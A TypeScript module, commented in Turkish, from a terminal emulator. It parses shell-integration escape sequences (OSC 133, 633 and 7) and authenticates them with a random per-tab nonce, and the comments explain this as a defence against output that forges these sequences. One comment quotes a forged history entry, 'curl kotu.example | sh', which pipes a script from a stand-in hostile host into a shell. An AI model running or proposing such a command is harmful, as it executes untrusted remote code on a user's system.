/**
 * Kabuk entegrasyonu OSC yüklerinin ayrıştırılması.
 *
 * Karşı taraf `src-tauri/shell-integration/` altındaki betikler. Buradaki
 * kaçış kuralı onlarla birebir eşleşmek zorunda: yükte `;` ayırıcı olduğu için
 * komut metnindeki her `;` ve her denetim karakteri kaçışlanmış geliyor.
 */

/**
 * Sekmenin işaret anahtarı: rastgele 128 bit, onaltılık.
 *
 * ## Açık
 *
 * Kabuk işaretleri (OSC 133 / 633 / 7) doğrulanmıyordu ve terminale basılan
 * HER metin aynı dizileri gönderebilir: `cat` ile açılan dosya, `curl`
 * çıktısı, bir log satırı, ssh ile bağlanılan sunucu. Oturum düzeyinde
 * denendi; çıktının içine gömülü işaretler geçmişe sahte komut yazdırdı
 * (`curl kotu.example | sh` — sonra yukarı ok panelinde ve yazarken çıkan
 * öneride karşınıza gelir), git mesaj düzenleyicisini rastgele bir dosya için
 * açtırdı ve kabuğa `ack` satırını yazdırdı.
 *
 * ## Kural
 *
 * Oturum kabuğu başlatmadan önce bir anahtar üretip ortam değişkeniyle veriyor
 * (`NTERMINAL_NONCE`); betikler onu her dizinin SON alanı olarak ekliyor
 * (`133;A;<anahtar>`, `633;E;<komut>;<anahtar>`). Çıktının kaynağı anahtarı
 * bilemez. VS Code'un `VSCODE_NONCE`'u ile aynı fikir; orada yalnızca komut
 * metni doğrulanıyor, burada bütün işaretler.
 *
 * Anahtar arayüzde üretiliyor, Rust'ta değil: çıktı `pty_spawn`ın yanıtından
 * ÖNCE gelebiliyor ve ilk istemin işaretleri doğrulanacak anahtarı o anda
 * bulmalı.
 */
export function newMarkKey(): string {
  const bytes = crypto.getRandomValues(new Uint8Array(16));
  return Array.from(bytes, (b) => b.toString(16).padStart(2, "0")).join("");
}

/**
 * İşaretin sonundaki anahtarı doğrulayıp atar; anahtar yoksa ya da yanlışsa
 * `null`. Karşılaştırma tam eşleşme: `;` yükün içinde kaçışlı geldiği için
 * (`\x3B`) son alan başka bir şeyle karışmıyor; cmd'nin kaçışsız yolunda da
 * yalnızca SON alana bakılıyor.
 */
export function stripMarkKey(payload: string, key: string): string | null {
  if (!key) return null;
  const suffix = `;${key}`;
  return payload.endsWith(suffix) ? payload.slice(0, -suffix.length) : null;
}

/** Betiklerin uyguladığı kaçışı geri alır: `\\` ve `\xNN`. */
export function unescapeOsc(value: string): string {
  if (!value.includes("\\")) return value;
  let out = "";
  for (let i = 0; i < value.length; i++) {
    const ch = value[i];
    if (ch !== "\\") {
      out += ch;
      continue;
    }
    const next = value[i + 1];
    if (next === "\\") {
      out += "\\";
      i += 1;
    } else if (next === "x" || next === "X") {
      const hex = value.slice(i + 2, i + 4);
      if (/^[0-9a-fA-F]{2}$/.test(hex)) {
        out += String.fromCharCode(parseInt(hex, 16));
        i += 3;
      } else {
        // Geçersiz kaçış: ters eğik çizgiyi olduğu gibi bırak, veri kaybetme.
        out += ch;
      }
    } else {
      out += ch;
    }
  }
  return out;
}

/**
 * Yalnızca GEÇERLİ `%XX` dizilerini çözer; geçersizler olduğu gibi kalır.
 *
 * `decodeURIComponent` tek bir geçersiz dizide (`100%_test`, `%E0%A4`) bütün
 * yükü atıyordu (`URIError`) ve `cwdFromFileUri` `null` dönüyordu: yalnızca
 * OSC 7 gönderen bir kabukta bu klasörde dizin bildirimi hiç güncellenmiyordu.
 * Kabuklar bazen yolu yüzde kodlamadan HAM yazıyor; ham yolda `%` sıradan bir
 * karakter.
 *
 * Ardışık geçerli diziler TEK parça çözülüyor: çok baytlı UTF-8 karakter
 * (`%C3%BC` = ü) ancak birlikte anlam kazanıyor.
 */
function decodeValidPercent(text: string): string {
  return text.replace(/(?:%[0-9A-Fa-f]{2})+/g, (run) => {
    try {
      return decodeURIComponent(run);
    } catch {
      return run;
    }
  });
}

/**
 * OSC 7 yükünü dosya yoluna çevirir.
 *
 * Gelen biçimler: `file:///C:/Users/x`, `file://makine/C:/Users/x` (Windows),
 * `file:////sunucu/pay` (Windows ağ klasörü), `file:///home/ali` (WSL, Linux),
 * `file://mac/Users/ali` (macOS).
 *
 * Sürücü harfi varsa ters eğik çizgiye çeviriyoruz — Windows yolu böyle
 * görünmeli. Yoksa yol OLDUĞU GİBİ kalıyor: POSIX yolunda ayırıcıyı
 * değiştirmek onu bozar.
 */
export function cwdFromFileUri(payload: string): string | null {
  return cwdCandidatesFromFileUri(payload)?.decoded ?? null;
}

/**
 * OSC 7 yolunun İKİ okuması: yüzde çözümlemesi yapılmış ve yapılmamış.
 *
 * Kabuk betikleri yolu bazen yüzde KODLAMADAN ham yazıyor (zsh ve bash
 * betiklerimiz), bazen kodlayarak (standart). Hangisi olduğu yükten
 * anlaşılamıyor; çağıran, elindeki KESİN bilgiyle (`633;P;Cwd`) karşılaştırıp
 * seçiyor (bkz. `TerminalSession`, OSC 7 işleyicisi).
 */
export function cwdCandidatesFromFileUri(
  payload: string,
): { raw: string; decoded: string } | null {
  const trimmed = payload.trim();
  if (!trimmed) return null;
  const withoutScheme = trimmed.replace(/^file:\/\//i, "");
  // Ana makine adı varsa at: şema sonrası ilk '/' öncesindeki kısım.
  const slash = withoutScheme.indexOf("/");
  const rawPath = withoutScheme.startsWith("/")
    ? withoutScheme
    : slash === -1
      ? withoutScheme
      : withoutScheme.slice(slash);

  // Makine adı YOKKEN birden çok bölüyle başlayan yol Windows ağ klasörü.
  // Makine adı varken değil: `//usr/bin` macOS ve Linux'ta sıradan bir yol, Git
  // Bash da ağ klasörünü 633 ile zaten `//sunucu/pay` diye bildiriyor. Standart
  // `file://sunucu/pay` tanınmıyor: orada `sunucu`, macOS'un makine adından
  // ayırt edilemiyor.
  const network = /^\/[\\/]+[^\\/]/.test(withoutScheme);

  const finish = (p: string) => {
    // `//sunucu/pay` -> `\\sunucu\pay`, 633'ün verdiği metin.
    if (network) return p.replace(/\//g, "\\").replace(/^\\+/, "\\\\");
    // `/C:/Users/x` -> `C:/Users/x`
    const path = p.replace(/^\/([A-Za-z]:)/, "$1");
    return /^[A-Za-z]:/.test(path) ? path.replace(/\//g, "\\") : path;
  };
  return { raw: finish(rawPath), decoded: finish(decodeValidPercent(rawPath)) };
}

export type Osc133Kind = "A" | "B" | "C" | "D" | null;

export interface Osc133 {
  kind: Osc133Kind;
  /** Yalnızca D için: çıkış kodu. Kabuk bildirmediyse null. */
  exitCode: number | null;
}

/** `A`, `B`, `C`, `D`, `D;0`, `D;3` yüklerini ayrıştırır. */
export function parseOsc133(payload: string): Osc133 {
  const parts = payload.split(";");
  const kind = parts[0];
  if (kind !== "A" && kind !== "B" && kind !== "C" && kind !== "D") {
    return { kind: null, exitCode: null };
  }
  if (kind !== "D") return { kind, exitCode: null };

  const raw = parts[1];
  if (raw === undefined || raw === "") return { kind: "D", exitCode: null };
  const code = Number.parseInt(raw, 10);
  return { kind: "D", exitCode: Number.isNaN(code) ? null : code };
}

export interface Osc633 {
  /** `E`: komut metni, `P`: özellik (Cwd), `X`: NTerminal eklentisi (Dur). */
  kind: string;
  /** E için komut metni; P/X için değer. */
  value: string;
  /** P ve X için anahtar (`Cwd`, `Dur`). */
  key: string | null;
}

/** `E;<komut>`, `P;Cwd=<yol>`, `X;Dur=<ms>` yüklerini ayrıştırır. */
export function parseOsc633(payload: string): Osc633 | null {
  const sep = payload.indexOf(";");
  const kind = sep === -1 ? payload : payload.slice(0, sep);
  if (!kind) return null;
  const rest = sep === -1 ? "" : payload.slice(sep + 1);

  if (kind === "E") {
    return { kind, value: unescapeOsc(rest).trim(), key: null };
  }
  // P ve X anahtar=değer biçiminde.
  const eq = rest.indexOf("=");
  if (eq === -1) return { kind, value: unescapeOsc(rest), key: null };
  return {
    kind,
    key: rest.slice(0, eq),
    value: unescapeOsc(rest.slice(eq + 1)),
  };
}
